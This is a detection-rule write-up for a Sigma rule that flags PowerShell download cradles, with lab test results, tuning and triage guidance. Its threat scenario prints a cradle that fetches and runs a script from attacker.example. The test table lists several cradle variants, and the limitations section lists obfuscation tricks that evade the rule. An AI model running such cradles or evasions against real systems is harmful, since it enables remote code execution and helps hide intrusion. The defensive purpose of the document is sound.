# WTD-002: PowerShell Download Cradle Executes Remote Code in Memory

| | |
| --- | --- |
| **Detection ID** | WTD-002 |
| **Rule file** | [`posh_ps_download_and_execute_cradle.yml`](posh_ps_download_and_execute_cradle.yml) |
| **ATT&CK** | Execution: [T1059.001 PowerShell](https://attack.mitre.org/techniques/T1059/001/) · Command and Control: [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| **Log source** | Sigma `ps_script` (Windows) |
| **Severity** | High |
| **Sigma status** | `test` |
| **Validation status** | Lab-validated on 9 December 2026 (PowerShell Event ID 4104) |

## Description

Alerts when a single PowerShell script block both **downloads** content from the web and **executes** code with `Invoke-Expression` (alias `iex`). This combination is a "download cradle": a remote script is fetched straight into memory and run, without ever being saved to disk.

## Threat scenario

An attacker who can run a command on the host (through a phishing document, a "ClickFix" lure that tricks the user into pasting a command into the Run dialog or a terminal, or a stolen remote-access session) runs a one-liner such as:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://attacker.example/stage2.ps1')
```

The second stage (a loader, a post-exploitation framework or a credential stealer) runs in memory, so file-based scanning sees nothing on disk. Commodity malware, initial-access brokers and hands-on-keyboard intruders all use cradles, and the ATT&CK T1105 page quotes this exact pattern.

## Required telemetry

| Source | Event | Prerequisite |
| --- | --- | --- |
| PowerShell/Operational | 4104 (Script Block Logging) | Script block logging enabled ([`lab/audit-policy/Enable-LabLogging.ps1`](../../../lab/audit-policy/Enable-LabLogging.ps1)) |
| Sysmon | 1 (for triage) | Links the 4104 process ID to its parent process and command line |
| Microsoft Defender | 1116 / 1117 (for triage) | Shows cradles Defender blocked before PowerShell started (see Testing) |

Script block logging records the code PowerShell actually compiles. A cradle is therefore logged whether it arrives through `-Command`, a script file, or `-EncodedCommand` (in which case 4104 holds the decoded text).

## Detection logic

- `selection_download`: the script block contains a download method: `.DownloadString(`, `.DownloadData(`, `Invoke-WebRequest`, `Invoke-RestMethod`, or the aliases `iwr` / `irm`. The aliases are matched with a space or `(` in front, or at the very start of the script block. A bare `irm ` would also match the end of `-Confirm `, which appears in many ordinary scripts.
- `selection_execute`: the script block contains `Invoke-Expression`, `iex `, `iex(`, `|iex` or `| iex`.
- `condition`: both must be true.

Requiring both halves is what keeps the rule quiet. Admins download files with PowerShell every day, and `Invoke-Expression` on its own has legitimate uses. The two together in one script block is much rarer.

## Example activity

The 4104 `ScriptBlockText` of a detected event (record 630):

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:8402/WTDL-Test-WTD-002.ps1') # WTDL-Test WTD-002 cradle: webclient-short
```

About 0.1 seconds later, the same process logged the downloaded script as its own 4104 event (record 631): `Write-Output 'WTDL-Test WTD-002 downloaded script ran'`.

## Testing

**Method:** [`lab/simulations/WTD-002.ps1`](../../../lab/simulations/WTD-002.ps1) ran on the lab VM (Windows Server 2025, PowerShell 5.1) on 9 December 2026. It started a small web server bound to `127.0.0.1` only, so no traffic left the VM. The server served a one-line script that prints a marker. The simulation then ran five cradles and three look-alikes, each in its own child `powershell.exe -Command`. The 5 minutes of logs were exported with [`lab/Export-LabLogs.ps1`](../../../lab/Export-LabLogs.ps1) and hunted on a Mac with Chainsaw v2.13.1 using its `sigma-event-logs-all.yml` mapping.

PowerShell also logs the simulation script's own text as a 4104 event. If the script contained both halves of a cradle, it would detect itself, so it builds the execute command names from pieces at runtime. That script block (record 605) is kept as a true negative.

| # | Case | Script block | Expected | Result |
| --- | --- | --- | --- | --- |
| 1 | True positive | `IEX (New-Object Net.WebClient).DownloadString(...)` | Alert | Alert (4104 record 630) |
| 2 | True positive | `Invoke-Expression ((New-Object System.Net.WebClient).DownloadString(...))` | Alert | Alert (4104 record 636) |
| 3 | True positive | `IEX (Invoke-WebRequest -UseBasicParsing -Uri ...).Content` | Alert | **Not run: blocked by Microsoft Defender** (see below) |
| 4 | True positive | `Invoke-RestMethod -Uri ... \| IEX` | Alert | Alert (4104 record 642) |
| 5 | True positive | `IEX ([Text.Encoding]::UTF8.GetString((New-Object Net.WebClient).DownloadData(...)))` | Alert | Alert (4104 record 648) |
| 6 | True negative | `Invoke-WebRequest ... -OutFile ...` (download only) | No alert | No alert (record 654) |
| 7 | True negative | `(New-Object Net.WebClient).DownloadFile(...)` (download only) | No alert | No alert (record 659) |
| 8 | True negative | `Invoke-Expression 'Write-Output ...'` (local string only) | No alert | No alert (record 664) |
| – | True negative | The simulation script itself | No alert | No alert (record 605) |

**Result:** 4 detections on 4 events, all true positives: every cradle that actually ran was detected. All 4 look-alikes were logged and not detected. Nothing else in the window triggered the rule.

**Test 3 was blocked by Microsoft Defender** before PowerShell started. Defender flagged the command line as `Trojan:Win32/ClickFix.CCB!MTB` (Event ID 1116, twice), then logged a "Remove" action (1117). Security 4688 recorded three process-creation attempts with the cradle in the command line. One of them repeats the program path, which looks like PowerShell retrying. There is no Sysmon 1 event and no 4104 event, because the PowerShell code never ran, so this rule had nothing to detect. Defender was left fully enabled, as the project's safety rules require. Test 3 is therefore counted as "not run", not as a detection or a miss. It behaved the same way in an earlier run that day.

The same day, an accidental paste of the simulation's printed output into a console produced 4104 events with cradle text, which the rule also matched. Those events were excluded: the evidence comes from a separate, clean run, exported with a 5-minute window.

**Evidence:**
- Hunt: [`evidence/WTD-002/chainsaw-hunt-2026-12-09.txt`](../../../evidence/WTD-002/chainsaw-hunt-2026-12-09.txt) and [`.json`](../../../evidence/WTD-002/chainsaw-hunt-2026-12-09.json)
- Blocked test 3 (Defender 1116/1117 and Security 4688): [`evidence/WTD-002/chainsaw-search-blocked-test3-2026-12-09.json`](../../../evidence/WTD-002/chainsaw-search-blocked-test3-2026-12-09.json)
- Automated tests: 4 true-positive and 4 true-negative events in [`tests/`](tests/), checked by `pytest` in CI.

## Expected false positives

- **Software bootstrap installers** whose official install command is itself a cradle. For example, Chocolatey's installer runs `iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))` and Scoop's runs `irm get.scoop.sh | iex`.
- **Admin and deployment scripts** that download and run configuration scripts from internal servers.
- **Security and IT tooling** that loads PowerShell modules this way.

None appeared in the lab, but the lab VM is quiet. Expect some in a real environment, mostly from a small number of hosts and admin accounts.

## Tuning recommendations

- **Baseline first:** run the rule over 7 to 30 days of real data and group hits by user, host and URL.
- **Exclude by exact URL plus user or host**, for example a specific internal deployment server used by a specific service account. Don't exclude by domain alone, and never by a cmdlet name.
- **Raise to critical** when the URL is a raw IP address, a paste or file-sharing site, or a newly registered domain, or when the parent process (from Sysmon 1) is `explorer.exe` (the Run dialog, typical of ClickFix), an Office application, a browser or a script host.
- **Pair with WTD-001:** a cradle inside an encoded command fires both rules, which is a strong signal.

## Known limitations

- **Defender-blocked variants are invisible to this rule:** a cradle that Defender stops at process creation never runs, so there's no 4104 event (test 3). Cover these with Defender alerts and Security 4688, not with this rule.
- **String obfuscation:** building the command names at runtime (`'I'+'EX'`, backticks like ``I`E`X``, `&` with `[scriptblock]::Create()`, `.Invoke()`) avoids both selections. The simulation itself relies on this trick to avoid detecting itself, which shows how easy the bypass is.
- **Split across script blocks:** running the download and the execute as separate commands (for example `$s = (New-Object Net.WebClient).DownloadString(...)` then `iex $s` typed separately) logs two script blocks, neither of which matches. Very large scripts are also split into several 4104 parts.
- **Other download methods:** `System.Net.Http.HttpClient`, `Start-BitsTransfer`, `Msxml2.XMLHTTP`, COM objects and non-PowerShell tools (`certutil`, `curl.exe`) aren't covered.
- **Loose alias matching:** `iex ` can in theory match a longer word ending in "iex", and the `iwr`/`irm` forms need a space, `(` or the start of the block in front of them.
- **PowerShell 7 untested:** the rule applies to the `PowerShellCore/Operational` log as well, but PowerShell 7 isn't installed on the lab VM.
- **No network telemetry:** the lab's Sysmon config doesn't log network connections (Sysmon 3), so the rule can't confirm that the download succeeded.
- **Lab realism:** a single quiet VM, a built-in Administrator account and a local web server say little about false-positive rates on busy production systems.

## Triage guidance

1. **Read the script block:** note the URL and what was executed.
2. **Find the second stage:** the downloaded script is usually logged as the very next 4104 event from the same process ID (`Execution ProcessID` in the event's System section), within a second. Read it to see what actually ran.
3. **Who and where:** link the process ID to Sysmon 1 for the user, parent process and full command line. A parent of `explorer.exe` suggests a user pasted it into the Run dialog (ClickFix).
4. **Check Defender:** look for 1116/1117 events on the host around the same time.
5. **Escalate** if the URL is external or unknown, the second stage loads further code, touches credentials or adds persistence, or the user and host don't normally run admin scripts.

## References

- [MITRE ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [MITRE ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [Microsoft Learn: about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
